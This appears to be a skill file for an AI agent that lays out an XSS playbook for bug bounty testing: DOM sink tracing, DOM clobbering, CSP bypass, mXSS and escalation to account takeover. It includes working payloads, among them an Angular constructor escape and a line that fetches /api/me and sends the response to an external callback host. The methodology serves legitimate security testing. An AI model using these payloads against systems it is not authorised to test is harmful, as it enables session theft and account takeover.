---
name: xss-deepdive
description: "XSS deep dive: DOM clobbering, CSP bypass, mXSS, gadget hunting, sink tracing"
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    tags: [skills, security, xss, exploitation]
    related_skills: [web-exploitation, api-hacking, bug-bounty-reporting]
---

# XSS Deepdive

Adaptive cross-site-scripting playbook beyond the reflected/stored basics: sink tracing in client JS, DOM clobbering, CSP bypass, mXSS, and gadget chaining to account takeover. Vector choice comes from what the app actually renders, not a fixed payload list.

## When to Use
- A page reflects input into HTML/JS, client-side code writes to `innerHTML`/`document.write`/`eval`/jQuery sinks, a rich-text/markdown editor renders user content, a CSP is deployed (fingerprint it, don't assume it blocks), or an admin sees user-controlled data.

## Procedure

1. **Map the render path.** From verified notes: which parameters land in HTML body vs attribute vs `<script>` vs URL (href/src) vs CSS context; which client JS libraries exist (grep loaded bundles for sinks: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `setAttribute('href')`, `$(), jQuery `.html()`); which sanitizer runs (DOMPurify version, sanitize-html config).
   *Check:* table of injection contexts → matching payload class (context decides `<img onerror>` vs `"autofocus onfocus=` vs `</script><script>` vs `javascript:` URI).

2. **Trace DOM sinks to sources.** For each sink found in bundles, locate the source feeding it (`location.hash`/`search`, `postMessage` listeners — check `origin` validation, `document.referrer`, `name`, stored JSON from API). Test the full source→sink chain in-browser, not the sink alone: `https://target/#<img src=x onerror=alert(1)>` style hash payloads, `postMessage` fuzzer via console.
   *Check:* screenshot/console capture of the alert with the full URL or message that triggered it.

3. **Attribute/DOM clobbering when script is filtered.** If `<script>`/handlers are stripped but attributes pass: anchor clobbering (`<a id=config>` overriding `window.config` used by page JS), form clobbering (`document.forms.x.value`), `name` attribute overwriting built-ins. Combine with gadget: clobber a config flag the app's own code `eval`s or writes to HTML.
   *Check:* the page's own JS executes the injected value — evidence is the app's behavior changing, not a static payload echo.

4. **CSP bypass per actual header.** Read the exact `Content-Security-Policy` and pick from what's allowed: `script-src 'unsafe-inline'` → direct; allowed CDN domain → host payload on it (JSONP endpoint, AngularJS on old `unpkg` versions); `'unsafe-eval'` + Angular on page → `{{constructor.constructor('alert(1)')()}}`; `base-uri` unset → `<base href>` hijack of relative scripts; no `frame-src` lock → clickjacking-assisted XSS; `strict-dynamic` but a `postMessage`-loading loader → abuse its message. Missing `object-src` → `<object data=...>` fallback.
   *Check:* the bypass works in the real browser with the real header — CSP Evaluator output alone doesn't count.

5. **mXSS and sanitizer escape.** DOMPurify < specific versions: namespace confusion via SVG/MathML (`<svg><mtext><style>...`), mutation after sanitization (browser re-parses differently than sanitizer), innerHTML round-trip on the sanitized node itself. Test by re-serializing the sanitized output and re-injecting it. Also test the app's OWN re-render: markdow→HTML→DOM double-pass escapes.
   *Check:* payload survives sanitize+re-parse; quote the sanitizer version as context.

6. **Escalate to impact.** Plain `alert(1)` gets duplicated/nobounty — chain to: session mirror (`fetch('/api/me').then(r=>r.text()).then(t=>new Image().src='https://oast/'+btoa(t))`), CSRF-protected action automation using same-origin fetch with cookies, admin-viewer stealth payload for stored XSS, OAuth token interception in redirect flow. Then report per `skills/bug-bounty-reporting`.
   *Check:* impact chain evidence (exfiltrated data callback or action log) is captured; the payload runs on a fresh login (artifact check).

## Pitfalls
- `alert(1)` in YOUR browser ≠ stored XSS fires for the victim: admin/staff views render different escaping — verify with a payload variant per viewer role.
- Encoding wins are context-specific: `%0a` breaks `<textarea>` context, `&Tab;` works in some attribute parsers only; keep a per-context payload log, don't spray one list everywhere.
- CSP report-only mode still sends `Content-Security-Policy-Report-Only` — a "blocked" console doesn't prove enforcement; check which header name arrived.
- Self-XSS + no gadget = usually rejected; the chain (login CSRF, clobbering, OAuth) is the finding, quote the gadget code that makes it stick.
- DOMPurify "passed" means the sanitized HTML is clean in THAT parse — mXSS needs the re-parse round trip, test that explicitly.

## Verification (MANDATORY)
1. Reproduce from zero in a fresh session/incognito browser: the exact URL or stored payload fires the payload and shows raw evidence (console log, network callback) — tool-UI summaries don't count.
2. Negative control: an inert variant (`alert(1)` → `alert_(1)` or `<img src=x>` with no handler) must NOT fire — proves the check detects real execution, not just payload presence.
3. Artifact check: re-fire after 60s and after re-login — cached pages and lingering sessions fake stored-XSS success; confirm the payload lives in the actual stored data (re-fetch it).
4. Classify every finding CONFIRMED (evidence quoted) or REJECTED (reason quoted) and delete rejected items from the report draft.

## Handoff
- XSS needs a victim-side interaction → `skills/bug-bounty-reporting` (self-contained PoC doc).
- Token/creds exfiltrated via XSS → `skills/password-attacks` or `skills/api-hacking` for replay.
- Admin panel XSS → pivot with `skills/infra-pentest` if it reaches internal users.

## Scripts
- `scripts/dom_sink_grep.py` — grep a JS bundle (local path or URL) for DOM sinks (`innerHTML`, `outerHTML`, `document.write`, `eval`, `insertAdjacentHTML`, `setAttribute`, jQuery `.html`/`.append`) and sources (`location.hash/search/href`, `postMessage`, `referrer`, `name`, `URLSearchParams`); prints per-match line numbers + snippets and a source→sink candidate table for step 2's sink tracing.
  - `python3 scripts/dom_sink_grep.py https://cdn.jsdelivr.net/npm/jquery@3.6.0/dist/jquery.js --out report.md`
  - Use `--ctx N` to widen the snippet window. Candidate pairs are heuristic (not dataflow) — manually verify the chain in-browser per step 2.
